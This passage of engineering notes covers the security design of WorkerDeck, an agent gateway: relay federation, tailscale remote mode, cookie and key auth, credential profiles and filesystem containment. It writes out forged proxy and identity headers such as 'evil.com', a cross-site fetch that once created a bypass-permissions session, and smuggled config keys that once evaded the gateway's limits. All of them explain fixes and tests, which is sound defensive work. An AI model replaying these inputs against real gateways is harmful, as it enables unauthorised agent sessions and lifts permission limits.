  never write docs or UI copy that promise otherwise.
- **A multi-owner enrollment delegates every listed owner to that gateway.** `enroll mini --owners
  silkweave,tobias,ruli,dan` lets the mini speak for all four: its key, a bug in its profile owner
  mapping, or anyone holding its auth key can act as any of them toward every other gateway. Owners
  separate agents, not people: a shared gateway has one auth key, so everyone holding it is a
  co-administrator of every owner on it (approvals, sharing, team moves) until per-person login
  exists. Enroll the smallest set, and keep an owner off a gateway that person does not trust.
- **Every miss reads the same.** Unknown gateway, unknown session, a rule that denies, a ceiling
  that denies: `peek` answers nothing and `send` answers `no such session: gateway:id`. Never
  word them differently; that is how a peer learns what exists behind a rule.
- **A scoped session stays on its own gateway.** Nothing on the wire carries scope tags, so the
  composed directory lists no remote rows for a sender with any `scope` and refuses its remote
  sends. An embedding that scopes sessions and wants federation needs a new design, not a flag.
- **Remote ids are `gateway:session`, split on the first colon.** Local ids are UUIDs and never
  contain one; `parseRelayPeerId` also refuses a prefix that is not a valid gateway name, so a
  stray colon in a bare id still routes locally. The hop chain carries qualified ids across the
  wire (the relay qualifies bare ones with the sender's gateway), and a delivered message's
  `origin.sessionId` is the qualified id with `hostId` set, so the recipient's reply routes back
  through the same composed directory with no special case.
- **The relay key never reaches a child.** `WORKERDECK_RELAY_KEY` is read once by the CLI and
  deleted from `process.env`, and `GATEWAY_SECRET_ENV_KEYS` strips it from every engine and shell
  env. The relay stores only a SHA-256 of each key; `hello` compares digests in constant time, and
  a wrong key and an unknown gateway close with the same code.
- **Hot reload hands the socket over; it does not reconnect.** `server.releaseRelay()` parks the
  live connection in a `Symbol.for` slot before `close()`, and the next generation's
  `createRelayLink` adopts it when the config identity matches and calls `setHost`, so the relay
  never sees the gateway drop. A mismatched identity closes the old one and dials fresh.
- **Terminal close codes slow the retry, they do not stop it.** A bad key, a revoked enrollment or
  a wire version mismatch is logged once and retried at the backoff ceiling (60 s), so fixing the
  relay side heals the gateway without a restart and a misconfiguration does not spam the log.
- **Plain `ws://` is allowed.** TLS is optional (`--tls-cert` / `--tls-key`); the relay warns once
  when it binds off loopback without it. Use a tailnet or a TLS proxy: the gateway key is in the
  `hello` frame. For a self-signed certificate the gateway sets `relay.caFile`.
- **Status has no network path.** `GET /status` answers only on `<state-dir>/relay.sock` (0600),
  never on the relay's port, so a same-host reverse proxy cannot expose it and `--tls-cert` has no
  bearing on `status`. Do not move it back onto the port behind a loopback check: behind a proxy
  on the relay's machine every request arrives from loopback. A socket that answers at startup
  means another relay owns the state dir, and the second refuses to start; one that does not
  answer is stale from a crash and is replaced.
- **The relay's request timeout must stay below the requester's** (8 s at the relay, 10 s in
  `connectRelay`), so a slow target gateway produces the relay's clean `timeout` answer rather than
  a requester-side abort racing it. Heartbeat is a WS ping every 15 s with the drop at two missed
  intervals, which is the "half-open socket clears within about 45 s" figure.
- **A hot reload re-reads an edited config file, but not what it imports.** `loadConfigFile`
  imports `workerdeck.config.mjs` with a `?mtime=` query, so an edit lands on the next reload
  (verified live 2026-10-01). A module the config itself imports is still cached for the life of
  the process: the hot-reload resolve hook only versions URLs under `packages/`.

## Remote mode (`tailscale serve`)

Verified 2026-11-26 against tailscale 1.104.7 (macOS) with a header-echo server behind
`tailscale serve --bg --https 8443 http://127.0.0.1:<port>`.

- **`serve` replaces the forwarding headers, it never appends.** A client-sent `X-Forwarded-For:
  1.2.3.4`, `X-Forwarded-Proto: http` or `X-Forwarded-Host: evil.com` arrives as the caller's
  tailnet IP, `https` and the real `<host>.ts.net:<port>`. The socket peer is always `127.0.0.1`,
  so without `trustProxy` every tailnet client looks like loopback (one throttle bucket, no
  `Secure` cookie, a refused https Origin).
- **`Host` passes through unchanged** (`<host>.ts.net:8443`, port included unless 443), and so does
  the browser's `Origin`.
- **`Tailscale-User-Login` / `-Name` / `-Profile-Pic` are overwritten for an untagged user**, also on a
  WebSocket upgrade: a forged `Tailscale-User-Login: evil@x.com` arrived as the real login. A
  request from a tagged device carries none (Tailscale's docs; not reproduced here). A local process
  that dials the loopback port directly can still send any of these headers, so they are
  attribution, never authentication.
- **WebSocket upgrades pass over HTTP/1.1.** curl's default HTTP/2 to the ts.net name gets a plain 200
  instead (no extended CONNECT); browsers fall back to HTTP/1.1 for `ws`, so the dashboard is fine.
- **`serve --bg --https <port>` silently overwrites whatever that port served.** Read
  `tailscale serve status --json` first (`TCP["<port>"].HTTPS`, `Web["<host>:<port>"].Handlers["/"].Proxy`)
  and pick another port when the existing route is not ours. A route may point at a dead port and
  still be someone's: this Mac carries a `:443 -> 127.0.0.1:8190` route with nothing listening.
- **Removing a route that does not exist fails** (`tailscale serve --https=<port> off` exits 1,
  "handler does not exist"), so removal checks status first. A `--bg` route persists in tailscaled's
  own state across restarts and reboots until removed.
- **`--remote` forces auth where every other loopback rule waives it.** `generateAuthKey` is true in
  remote mode whatever `allowUnauthenticated`, `--insecure` or `insecureHosts` say, and those three
  (plus a non-loopback `--host` and `auth.trustProxy: false`) are refused with a `ConfigError`
  rather than overridden: a remote gateway that ran keyless would be a shell for the whole tailnet.
  `startInstance` asserts it again on the live auth. `allowedHosts` stays `null` (auth is on).
- **`trustProxy` is what makes the browser login work through `serve`**: without it `expectedOrigin`
  computes `http://127.0.0.1` against the browser's `https://<host>.ts.net` Origin, the cookie loses
  `Secure`, and the key throttle exempts every tailnet client as loopback. With it, a direct local
  client sends no `X-Forwarded-*` and is treated exactly as before.
- **`workerdeck remote enable` checks the live process, never the config.** `/auth/status` reports
  `remote: true` only from a remote-mode gateway; then `/v1/meta` must answer 401 without the key and
  200 with the state dir's key, and only then does `serve` run. A published URL that never answers
  as the gateway removes the route again. Disable removes the route first.
- **A pairing link's key lives in the fragment, and two places strip it.** The login page's inline
  script (`PAIR_SCRIPT`, admitted by the CSP's per-document hash) `replaceState`s it away before it
  submits the form. The dashboard strips it in `lib/strip-pair.ts`, imported **first** by `main.tsx`,
  because the router uses hash history and reads the hash at module load: a signed-in dashboard
  opened with `#pair=...` would otherwise route to it. Every client parses the link with
  `parsePairingLink` (protocol) or its Rust mirror `parse_pairing_link`; change both together.
- **`publicUrl` replaces Tailscale for pairing, not the remote-mode rules.** `pair-link` takes the address
  from `--public-url`, then the live gateway's `/auth/status` `publicUrl`, then the `serve` route, so
  VS Code's Pair a Device works unchanged. The config adds its origin to `allowedOrigins` (a proxy that
  rewrites `Host` otherwise fails the Origin check for the declared address). `--remote` still binds
  loopback and trusts the proxy, which suits a proxy on the same machine; a VPN that reaches the host
  directly needs `--host` and a key, without `--remote`.
- **`workerdeck service` runs the build that installed it, from that build's own folder.** The agent's argv is
  `process.execPath`, `process.execArgv` and the realpath of the CLI script, so a source run keeps its
  `--conditions` and swc flags; its `WorkingDirectory` is the script's directory because swc-node's register hook
  resolves itself from the working directory (a state-dir cwd fails with `ERR_MODULE_NOT_FOUND`). Install refuses an
  npx cache or fnm per-shell path, which vanish later. `restart`/`status` without `--state-dir` read it back from
  the plist. `KeepAlive` is `SuccessfulExit: false`: a crash comes back after `ThrottleInterval`, a clean exit stays
  down.
- **A LaunchAgent can read the login Keychain** (verified 2026-11-27, macOS 26): a `gui/<uid>` agent with a
  bare `PATH` ran `claude -p` on the Keychain login (`Claude Code-credentials`) with no prompt. LaunchAgents start
  only after the user logs in; a machine that boots to the login window runs nothing, so the setup-token broker
  (0600 file) is the fallback for an unattended box, not a Keychain workaround.
- **The node's own requests to its ts.net name go through `serve`** and carry its own tailnet IP and
  login, which makes a local end-to-end probe possible without a second device.

## Server, profiles & auth

- **`watchAuthSource` rides the registry's `onRegister`, so every door gets it.** It used to be
  attached by hand at `POST /sessions`, the queue's `createRunner` and the hot-reload adopt, and the
  parking wake (`#rebuild -> registry.register`) had none of the three, so a dormant or parked
  session woken on a `requireApiKey` gateway could run on subscription credentials. Anything that
  must hold for every live session belongs in `onRegister`, never beside one of the doors.
  `register` skips a re-register of the same runner, which is what keeps it from attaching twice.
  A different runner registered under a known id runs the old one's detachers first.
- **The session route parser matches whole segments and refuses bad escapes.** `/v1/sessionsX` is
  not session `X` (it 404s like any unknown path), and a malformed `%`-escape anywhere in a session
  path is a 400 (`HttpError`), never the 500 an uncaught `URIError` used to produce.
- **`writeFile`'s `mode` option applies only when the file is created**, so a 0600 write over an
  existing file silently keeps whatever bits that file already had. `auth-key.ts` follows its
  `writeFile` with an explicit `chmod` (regenerating over a file it has just judged corrupt,
  precisely where the old mode is not ours), and every other state file goes through the server's
  `lib/atomic-file.ts`, which chmods the temp file before the rename because the temp path
  `${path}.${pid}.tmp` is reusable by a later run of the same pid. The `chmod` reads redundant
  beside `mode` and is not.
- **Runtime profile CRUD is gated on three separate things, and all three matter.** `profileStore`
  must be supplied (absent, 404 "profile management is not enabled"), the principal must carry
  `canManageProfiles` (the CLI grants it to operator principals only), and `allowedConfigDirRoots`
  must contain the credential directory being asked for. Removing any one turns the other two into
  decoration; an empty root list refuses every managed Claude or Codex profile rather than allowing
  any, the safe direction but a confusing 403 on an ordinary request. The guard reads the field the
  engine uses (`configDir` for claude, `codexHome` for codex): it used to read `configDir`
  unconditionally, so every codex profile created over the API was refused for naming no
  `configDir` (fixed in `1e08f90`). A codex profile with no `codexHome` names no store of its own
  and is exempt, running on the server's own environment.
- **The API never accepts a credential, only a directory to resolve one from.** `configDir`/
  `codexHome` name a store the official SDK/CLI reads for itself; a field that carried a key would
  be a credential route on this surface, which the policy forbids. The guard is the root list, not
  a sanitizer.
- `createWorkerServer` refuses to start without `authenticate` unless `allowUnauthenticated: true`
  (loopback dev only). Keep it that way.
- **A browser cannot authenticate a WebSocket attach with a header**: the `WebSocket` constructor
  takes `(url, subprotocols)` and nothing else, and the one `authenticate` hook guards REST and the
  upgrade. A dashboard has exactly three options: a cookie (sent automatically on a same-origin
  upgrade), a query-string credential (`ClientOptions.buildWsUrl`), or a server-side proxy that
  stamps the credential on the tab's behalf. Baking a key into the served JS is not one of them.
  `packages/cli` takes the cookie route for the dashboard it serves itself, the reason it serves the
  app and `/v1` from one origin via `fallback`. Anything reached through `fallback` is outside
  `basePath` and gets no `authenticate` call: that namespace is the host's to guard.
- **Two deployment shapes, two auth models. Do not mix them up.**
  - **Tenant infra**: the operator's own clients (iOS, the VS Code extension, a dashboard on
    another machine) talking to the operator's own gateway, reusing the one global gateway key.
    Node clients send it as a header on both transports. A browser client cannot, so `createCliAuth`
    also accepts it as `?key=` on WebSocket upgrades only (`querySecret`), and `hostAuth()` in
    `packages/client` is the one place that builds those URLs. Confined to upgrades on purpose: a
    key in a query string is a permanent, replayable credential that lands in reverse-proxy access
    logs, so a leaked URL buys a single attach, never a REST call: `?key=` on REST stays
    unauthenticated.
  - **Embedded infra**: WorkerDeck inside a host product, serving that product's end users. The
    global key is wrong here (every user would hold the operator's secret), so these supply their
    own `authenticate`. A config file with `authenticate` sets `hostAuthenticates`, `createCliAuth`
    is then built with `secret: undefined`, and `instance.ts` routes the server's hook to the host's
    function, so the built-in scheme, cookie and `?key=` alike, is not consulted at all.
    `packages/server` itself never reads `?key=`; grep it before believing otherwise.
- Cookie auth means ambient authority, so CSRF is live: WebSocket upgrades are exempt from CORS,
  which makes an explicit `Origin` check (not `SameSite` alone) the actual defense on an attach.
- **A keyless gateway is ambient authority too, for every page the browser opens.** With no secret,
  `createCliAuth` used to return the open principal before looking at the request at all, and
  `readJsonBody` parsed any content type, so a `fetch(…, { mode: 'no-cors', body: '{"cwd":…,
  "permissionMode":"bypassPermissions"}' })` from any site created a session on `127.0.0.1:8787`.
  The keyless branch now applies the same origin verdict (foreign and `null` refused, absent
  admitted as a non-browser client), plus `Sec-Fetch-Site: cross-site` on an unsafe method or an
  upgrade, and the server refuses a non-JSON body (415). A safe cross-site GET is still admitted
  with no Origin, because the extension's webview loads keyless-gateway images with a plain `<img>`,
  and a browser cannot read that response cross-origin anyway.
- **The login-session table is keyed by `HMAC-SHA256(secret, token)`, and that keying does three
  jobs at once**: do not simplify it back to a plain digest of the token. The table is mirrored to
  `<stateDir>/auth-sessions.json` (`createAuthSessionStore`) so a restart does not sign every
  browser out while the cookie's 7-day ttl says it is still good; but what goes on disk must be
  worth nothing to whoever reads it, and rotating `--auth-key` must still invalidate every
  outstanding cookie. Keying by the secret gives all of it: the file holds neither the cookie value
  nor the secret (inverting either needs a preimage of a 256-bit input), and rows written under an
  old secret simply stop matching any lookup and age out on their own expiry, no revocation list, no
  fingerprint field. Logout still deletes a row, why this stayed a server-side table rather than a
  stateless signed token. The store is fire-and-forget by contract (the auth paths are synchronous):
  a store that cannot write degrades to "logins do not survive a restart", never refuses a login.
- The CLI's generated auth key is two halves of one promise. `resolveInstanceConfig` is pure (no
  I/O), so when auth is required off loopback with no key it only records `generateAuthKey`, and
  already stands the Host-header guard down (`allowedHosts: null`) on the strength of it.
  `startInstance` materializes the key (`<stateDir>/auth-key`, 0600, regenerated if corrupt,
  ephemeral when `stateDir` is null) and refuses to serve if `allowedHosts === null` while the
  built-in auth came up disabled. Keep that assert: it turns "auth believed on, secret undefined" (a
  silently open gateway wearing an authenticated banner) into a failed start. `insecureHosts`
  entries match the bind host literally (`0.0.0.0` waives auth only for the all-interfaces bind,
  never "any host") and fold into `allowedHosts`, which still fences an unauthenticated instance to
  loopback plus declared names against DNS rebinding.
- Profiles pin `CLAUDE_CONFIG_DIR` after the `buildRunnerConfig` hook (profile wins over hook-set
  env); profile `defaults` fill unset request fields only. An `ANTHROPIC_API_KEY` in the server env
  still outranks every profile's config-dir credentials (SDK chain): surface it, don't fight it. The
  oauth notice is per-profile.
- **Setting `CLAUDE_CONFIG_DIR` at all changes the CLI's credential source**, not just its config
  dir: set, credentials come from `<dir>/.credentials.json`; unset, the CLI's own resolution runs,
  which on macOS is the login Keychain, where `claude login` puts a claude.ai login. Pinning even
  the CLI's default `~/.claude` turns a working Mac login into "Not logged in, please run /login"
  (`apiKeySource` is `'none'` both ways, so it cannot discriminate). `claudeSessionEnv`
  (`core/src/engines/claude/session-env.ts`, which the gateway reaches only as the claude adapter's
  `sessionEnv` hook) skips the pin when the baseline env already lands the CLI in the
  profile's dir: load-bearing for the auto-detected `default` profile on a Mac, and its converse
  holds too, a baseline carrying a different `CLAUDE_CONFIG_DIR` is still overridden by the profile,
  or two profiles collapse into one identity. A profile whose dir is not the default needs its own
  credentials: run `CLAUDE_CONFIG_DIR=<dir> claude auth login`, or inject a long-lived
  `CLAUDE_CODE_OAUTH_TOKEN` via `buildRunnerConfig` (the launchd pattern in
  `examples/workerdeck.config.mjs`). The `checkCredentials` preflight probes each profile's exact
  session env with `claude auth status` at `listen()` and warns on a logged-out verdict: warn-only,
  silent on "couldn't check", off by default in the library, on in the CLI, and reads nothing but
  the `loggedIn` boolean.
- **On macOS a pinned dir has a Keychain copy too** (verified on the mini 2026-10-07, CLI 2.1.28x
  to 2.1.292): `Claude Code-credentials-<first 8 hex of sha256(dir path)>`. A process that can
  open the login Keychain (a launchd agent in the GUI session) reads and writes that item; ssh and
  cron cannot, and use `<dir>/.credentials.json`. Refresh tokens rotate, so using one dir from
  both sides stales the other copy: the gateway then fails every turn with "OAuth session expired
  and could not be refreshed" while `claude -p` over ssh works. For a service, use a
  `claude setup-token` the person issued, as `CLAUDE_CODE_OAUTH_TOKEN` for that profile, or keep
  each dir to one side. Never copy tokens out of either store (auth red lines).
- Profile management is doubly opt-in (`profileStore` AND `canManageProfiles`), and the two profile
  sets never mix: `profiles` from server options are code (immutable over HTTP, and win a name
  collision), while the store holds UI-created ones. `ProfileService.validate` is shared by startup and the
  routes, so a POSTed profile can never be one startup would have refused, and `managed` is
  recomputed on every response, never persisted or trusted from a client. A managed Claude or Codex
  profile needs `allowedConfigDirRoots`: naming a credential directory is choosing a credential
  store, so unset means the routes create provider profiles only. Profiles cannot be renamed:
  sessions and jobs are pinned to the name. A store redirects auto-detection rather than suppressing
  it: with a store wired, detected profiles are seeded into it on the first launch that finds it
  empty, arriving `managed` and editable instead of declared and immutable, and detection never
  writes again once the store holds anything. Without a store they stay declared. Opting out
  entirely is still `profiles: []`.
- Provider-session grants live on `ProfileInfo.session` (`capabilities`, `mcpServers`,
  `instructions`) and narrow, never widen, via `CreateSessionRequest.capabilities`; the gateway 400s
  a widening request rather than silently downgrading it. The enforcement is the gateway's alone:
  `createEngineSession` takes `config.capabilities ?? profile.session.capabilities` and lets the
  request value win outright, because by then the widening check has already run. A host calling
  `createEngineSession` directly with capabilities taken from a client owes that check itself. MCP
  is named, never configured, there: a transport config's headers can carry credentials and
  `ProfileInfo` is served by `GET /profiles`, so the names refer to servers the host connected in
  `createEngineRunner`, and `selectMcpTools` filters by the `<server>__<tool>` namespace. A provider
  session request carrying its own `mcpServers` is refused for the same reason (MCP tools are
  authoritative: a client that could name one could point an authoritative tool anywhere); Claude
  sessions still bring their own, since the CLI spawns them under the operator's own config dir.
- **Session notifications subscribe through `SessionRegistry.onRegister`, and three details of that
  seam are load-bearing.** (1) `register()` fires the hook per runner object, not per call:
  `prepare()` lists a runner and its caller registers what it returned, so a per-call hook fires
  twice for every Claude session and every notification is delivered twice. (2) The subscription
  starts at `runner.info().lastSeq`, because `Runner.subscribe(fn, afterSeq = 0)` replays the log;
  at 0, a session rebuilt from a park re-announces every permission request it ever made. (3) The
  `SessionInfo` snapshot is taken a microtask after the event, since listeners run inside `#emit`,
  before the runner has applied what the event means: read synchronously, a `session_closed`
  notification would report `status: 'starting'`. Seq and ts still come from the event, so identity
  and ordering are untouched, and the payload is read at send time, not delivery time, so it
  describes the session as the event left it, not as it is after three webhook retries. Session
  webhooks are server-wide, not per session: the whole point is to hear about sessions you did not
  create and are not attached to. The notifier's webhook delivery is a deliberate near-copy of the
  queue's job-webhook delivery rather than a shared helper, because coupling them would let a change
  to job deliveries silently change session ones.
- **Two CSRF details in `createCliAuth` sit beside the `Origin` rule above** (the verdicts live in
  `packages/cli/src/auth/origin.ts`). (a) The origin verdict
  is tri-state (`absent`/`ok`/`foreign`) because absence means different things per call site: every
  current browser sends `Origin` on cross-site POSTs and on every WS handshake, so absent means a
  non-browser client carrying no ambient cookie. Login and logout allow absent-Origin (curl-style
  provisioning) while unsafe methods and upgrades on a cookie-authenticated request require it
  present. (b) The cookie is `SameSite=Lax`, not Strict, on purpose: Strict drops the cookie on a
  top-level navigation from an external link, landing a logged-in operator on the login page, and
  buys nothing the explicit Origin check does not already cover; the real surfaces are
  same-site-different-port and the WS handshake, both of which need that check regardless of
  `SameSite`.
- **`cors: { origins }` is sharing policy, not a credential.** Preflights are answered before
  `authenticate` (browsers strip credentials from them, so they would otherwise 401), but every real
  request still goes through the hook: an allowlisted page that does not hold the key gets nothing.
  Two implementation rules: exact origins only, no wildcards or suffix matching, and
  `Access-Control-Allow-Credentials` is never sent, which keeps an ambient cookie from becoming
  cross-origin authority. WebSocket upgrades are exempt from CORS entirely and unaffected; their
  credential is whatever `authenticate` accepts on the handshake.
- **A `ProfileStore` holds no credentials, by construction.** `ProviderConfig.apiKeyEnv` is a
  variable name, and a Claude profile's `configDir` is a path; both are resolved against the
  server's own environment at session time. That is what makes a stored profile safe to write to
  disk and safe to serve from `GET /profiles`, the same rule `toDurableRecord` follows when it drops
  `env` from a persisted session config.
- **`SessionRunnerConfig` is a host-only superset of `CreateSessionRequest`, and the difference is
  host authority. The wire boundary is an allowlist projection, never a cast.** All three runner
  configs (`SessionRunnerConfig`, `CodexRunnerConfig`, `AiSdkRunnerConfig`) are the wire type
  intersected with fields only the gateway may set, and those fields are not decoration:
  `extraOptions` is spread *last* into the Claude SDK options, after everything the vet ladder
  decided, so `extraOptions: { permissionMode: 'bypassPermissions' }` walked past
  `disableBypassPermissions` and `extraOptions: { cwd }` past `allowedCwdRoots`; `env` is the base
  the profile pins `CLAUDE_CONFIG_DIR` onto, so every variable the profile does not pin
  (`ANTHROPIC_BASE_URL`) was the caller's, which is a credential route and an auth red line;
  `pathToClaudeCodeExecutable` and `codexPathOverride` name the binary the gateway spawns;
  `instructions` is the system prompt. `POST /sessions` used to cast the parsed body to
  `CreateSessionRequest` and `POST /jobs` stored its `session` block whole, the default
  `buildRunnerConfig` is the identity, and `vetCreateRequest` validated named fields in place, so
  every JSON key became a config key. Now that ladder (`routes/create-vet.ts`, the one both doors
  run) projects the body through protocol's `pickCreateSessionRequest` *before* its own checks and
  before the host's hook, whose contract is "request in, config out" and which cannot be expected
  to re-sanitize, and hands back the projected object: a door must use what it hands back, and the
  jobs door stores it, because the queue spreads the stored block into a config later (and projects
  again at `#start`, since a durable adapter can hold a record written before the door did). Two
  lists keep it honest and both fail typecheck rather than drift: `CREATE_SESSION_REQUEST_KEYS` in
  protocol is built from a `Record<keyof CreateSessionRequest, true>`, so a wire field added
  without an entry is a missing property; `HOST_ONLY_KEY_TABLE` in `lib/host-only-keys.ts` is a
  `Record` over `Exclude<keyof <the three configs>, keyof CreateSessionRequest>`, so a host-only
  field added to any engine is a missing property and one promoted onto the wire is an excess one.
  Each entry also says `'durable'` or `'transient'`, and that one table is both the create door's
  400 list and `toDurableRecord`'s allowlist, so a new host-only key has to decide whether it
  survives into a stored session record at the moment it is added. **A key an
  engine reads through an inline cast is invisible to that derivation**, which is why no adapter
  casts its config: `EngineAdapter<C>` types each adapter's `createRunner` on its own config
  (`codexAdapter` reads `codexPathOverride` off `CodexAdapterConfig`), so every key an engine reads
  is a declared field of one of the three configs. The unknown-key policy is
  deliberately two-tier. A known host-only name is a **400 naming it**: loud enough to diagnose an
  attack or an operator who put `extraOptions` in the wrong place. Any other unknown key is
  **dropped silently**, because `PROTOCOL_VERSION` is locked and an additive wire field is the
  documented way the protocol grows, so a newer client's new optional field must degrade on an
  older gateway, never hard-fail it. The corollary is that a host-only name is retired from the wire
  vocabulary for good: promoting one onto `CreateSessionRequest` would turn every older gateway's
  refusal into exactly the compatibility break the second tier exists to avoid. The projection
  decides *which* keys exist, not what they hold; value checks on the known fields stay the
  ladder's job. Proof in `server/test/create-boundary.test.ts` (every host-only name, both doors,
  the stored job record, and the four policies a smuggled key used to defeat) and
  `queue/test/queue.test.ts`.

- **`allowedCwdRoots` also admits a linked worktree whose main is inside a root.** Session, job and
  cut creation and `/sdk-sessions` call `sessionCwdAllowed` (`services/project-info.ts`): a cwd outside
  every root still passes when some enclosing linked worktree (walking up past nested clones and
  submodules) has its main checkout inside a root, read from the same pointer files as project identity
  with no git process. The pointers must agree both ways (`.git` names an admin dir under the main's
  `.git/worktrees/`, whose `gitdir` points back at that `.git`), and a worktree top that contains its own
  main (a `.git` file planted in a home directory) widens nothing. Worktrees of bare or
  `--separate-git-dir` repositories never pass. **Trust statement:** whoever can write an in-root
  repository's `.git` can make any directory they can also write a valid session cwd; `git worktree add`
  is exactly that, which is the point of the rule. Host-file roots widen the same way (`linkedWorktreeRoot`
  passed to `createHostFileRoots`: the worktree's realpath top acts as the root for that request, so it is
  never an entry itself and `/fs/roots` still lists only the configured roots); profile `configDir` roots
  are not widened. One root rule serves every file route, so with `--fs-write` the write, mkdir, delete and
  rename routes reach a linked worktree too, and they can write the in-root half of such a pointer
  (`.git/worktrees/<x>/`) themselves: the same trust statement, since only the operator holds those routes. Every root comparison (`cwdAllowed`) is by realpath, resolved through the deepest existing
  ancestor, so a symlink inside a root that points outside is refused and a path not created yet is judged
  by where it would land; an entry that exists but does not resolve (a dangling link, a loop) matches no root.

## Profile accounts (`claude setup-token` broker, `ProfileInfo.account`)

- **The CLI does the OAuth, we only relay.** `server/src/accounts/setup-token.ts` runs the official
  `claude setup-token` under `@lydell/node-pty` (optional dep: absent, connect answers 501), shows
  the URL it prints and writes back the pasted code. Never call Anthropic's authorize or token
  endpoints ourselves, never present Claude Code's client id from our code, never write a
  `.credentials.json`: those stay auth red lines.
- **Parse the screen, not lines.** The CLI draws with cursor moves, so stripped of ANSI it loses
  its spaces ("Pastecodehere"). `screenText` turns cursor moves into a space, the URL comes from a
  regex (wide `cols: 400` so it never wraps) and the prompt from a whitespace-insensitive match.
  The URL is ready only once the paste prompt is drawn.
- **The code and its Enter must be two writes**, ~800 ms apart. In one write the CLI takes the pair
  as a paste and the Enter never submits (the spike hung 37 s). The fake CLI in
  `server/test/fixtures/fake-setup-token.mjs` models exactly that, so a regression fails the suite.
- **Success exits 0 on its own**, ~2 s after Enter, with `sk-ant-oat01-...` (108 chars) on screen;
  the driver takes the token at exit, or 1.5 s after first seeing it. A wrong code prints
  `OAuth error ... Press Enter to retry.` and stays alive: we kill it and the user starts over.
  Nothing is written to the credential store; the CLI does write `.claude.json` and `backups/`
  into `CLAUDE_CONFIG_DIR` before sign-in.
- **The raw PTY stream is never logged** and errors carry fixed strings only. The token lives in
  `<configDir>/workerdeck-account.json` (0600, atomic write), never in `profiles.json`, a response,
  an event or `session_info`; `ProfileInfo.account` is `{ kind, connectedAt, expiresAt }` read from
  that file per response. `saveManaged` drops a client-sent `account`.
- **Injection is in `buildRunner`, not `buildRunnerConfig`**: read afresh on every build, so a
  reconnect reaches the next session and a woken one, and `env` is a transient host-only key, so a
  parked record never carries the token to disk. A connected profile's session env drops
  `ANTHROPIC_API_KEY` and `ANTHROPIC_AUTH_TOKEN` (both outrank `CLAUDE_CODE_OAUTH_TOKEN` in the CLI
  chain). `sessionEnvFor` adds it too, so the credential probe sees the token; the setup-token child
  gets `baseSessionEnvFor` (no token, all three keys stripped, `BROWSER=true` so a server never
  opens a browser).
- **Scope**: the token is `user:inference` only. No claude.ai connectors, no Remote Control.
  Nor the subscription usage endpoint: `/api/oauth/usage` answers 403 `oauth_scope_insufficient`
  (needs `user:profile`), and `count_tokens` accepts it but carries no rate-limit headers (CCStatusBar, 2026-10-13).
  `ProfileInfo.connectors: false` sets `ENABLE_CLAUDEAI_MCP_SERVERS=false` for any login; the
  inverse gotcha is that variable inherited from an operator's env silently disables them today.
- **Guard order**: Claude engine, declared (403), `configDirGuard`, then `canManageProfiles` or the
  host's `accounts.canConnect(principal, profile)`. One attempt per profile: a new connect cancels
  the old one, an attempt dies after 10 minutes, a failed complete closes it, and `close()` (also on
  hot reload) kills every child.
- **A token session reports `apiKeySource: 'none'`** (paid `smoke:account`, 2026-10-08, CLI
  2.1.293), not `'oauth'`, so neither `requireApiKey` nor the subscription notice sees it. That is
  why `requireApiKey` is enforced here instead: connect answers 403 and `accountSessionEnv` never
  injects a stored token (disconnect still works, to clear a leftover one). The same smoke proved
  the token beats a bogus `ANTHROPIC_API_KEY` once that is dropped.
- **The sign-in host moves**: the CLI printed `https://claude.com/cai/oauth/authorize?...` where the
  spike saw `claude.ai`. Match on `/oauth/authorize?`, never on the host.
- **Expiry** is one protocol rule, `accountExpiry` (`expiring` inside 30 days, then `expired`), so
  web, VS Code and the gateway agree. The gateway logs once per profile per state at listen and
  every 12 h (`AccountService.watchExpiry`), and an expired token short-circuits the availability
  probe to `available: false` with a "reconnect" reason (`verdictFor`), so `requireAvailableProfile`
  refuses new sessions instead of letting them fail on auth. The token is still injected; we never
  fall back to another login silently.
- **node-pty is dead under Bun** (1.2.0-beta.15, Bun 1.4.2): the module loads, but its spawn-helper
  never execs, so nothing fires and connect times out on "no sign-in link". `loadPty` hands a Bun
  host `Bun.spawn({ terminal })` behind the same `PtyModule` seam (`services/bun-pty.ts`), which
  covers shells too. Found by the Silkweave Box, which runs the gateway in-process on Bun.
- **Unverified**: whether the CLI's Bash tool passes `CLAUDE_CODE_OAUTH_TOKEN` on to commands, and
  Linux PTY behaviour (both runs were on macOS).

### Codex device login (`codex login --device-auth`)

- **No PTY.** Unlike `claude setup-token`, codex (0.158.0 bundled, 0.161.0) prints the link
  (`https://auth.openai.com/codex/device`) and the one-time code (`XXXX-XXXXX`, 15 minutes) on plain
  pipes and then waits; `server/src/accounts/codex-device.ts` spawns it with `stdio` pipes and
  `NO_COLOR=1`. The code is taken after the words "one-time code", never by line position, and
  only once whitespace follows it: output arrives in chunks, and `KUIE-STXV` at a chunk end
  matches the pattern too (WD-Review B1).
- **codex owns the result.** Exit 0 means signed in; codex wrote its own `auth.json` (or keyring
  entry) under `CODEX_HOME`. We never read it: the profile's state is `ProfileInfo.available`
  from `codex login status`, re-probed (awaited) before `complete` answers. No `ProfileInfo.account`
  for codex. Sign out is `codex logout`; a non-zero exit, timeout or missing binary answers 502
  (never a 200 "signed out" while the login may still work).
- **Waiting is the client's loop.** There is no code to paste, so `complete` with `{ attemptId }`
  alone waits up to 25 s (`codexWaitMs`) and answers `{ pending: true }`; a second call while one
  waits is a 409, so a client must not run two loops (the ui dialog keeps its callbacks in a ref
  for that reason). A closed dialog leaves the child running until a new connect or the 15 min TTL.
- **A profile without its own `codexHome` is refused**: signing it in would log in the gateway
  operator's own `~/.codex`. The login child gets `OPENAI_API_KEY` / `CODEX_API_KEY` and the
  gateway secrets stripped. The fake CLI is `server/test/fixtures/fake-codex-login.mjs`.
- **Verified 2026-10-08** on a private gateway: a real sign-in to the end from the dashboard (codex
  wrote a 0600 `auth.json`, the profile turned available), then `DELETE .../account` (200, `auth.json`
  gone, profile unavailable); a second sign-out with nobody signed in also answers 200 (`codex logout`
  exits 0). **Unverified**: keyring-mode `CODEX_HOME`s, Linux.

## Host filesystem (`/v1/fs/*`)

- **`cwdAllowed` is not the containment check for these routes.** It resolves `..` and compares
  prefixes, sound for vetting an operator-typed cwd. The `/fs` routes walk paths the *agent* may
  have authored, so a symlink planted inside an allowed root defeats a lexical check.
  `host-files.ts` decides containment only on `realpath` output, and canonicalizes the roots
  themselves at startup (a root that is itself a symlink, `/tmp` -> `/private/tmp` on macOS,
  otherwise contains nothing). Requests go to `realpath` whole, never lexically collapsed first.
- **Every filesystem refusal is an identical `404 'not found'`**: outside the roots, escaped via
  symlink, dangling link, and genuinely absent are byte-identical, else the API becomes an
  existence oracle for paths outside the roots. `403` is reserved for verdicts that leak nothing
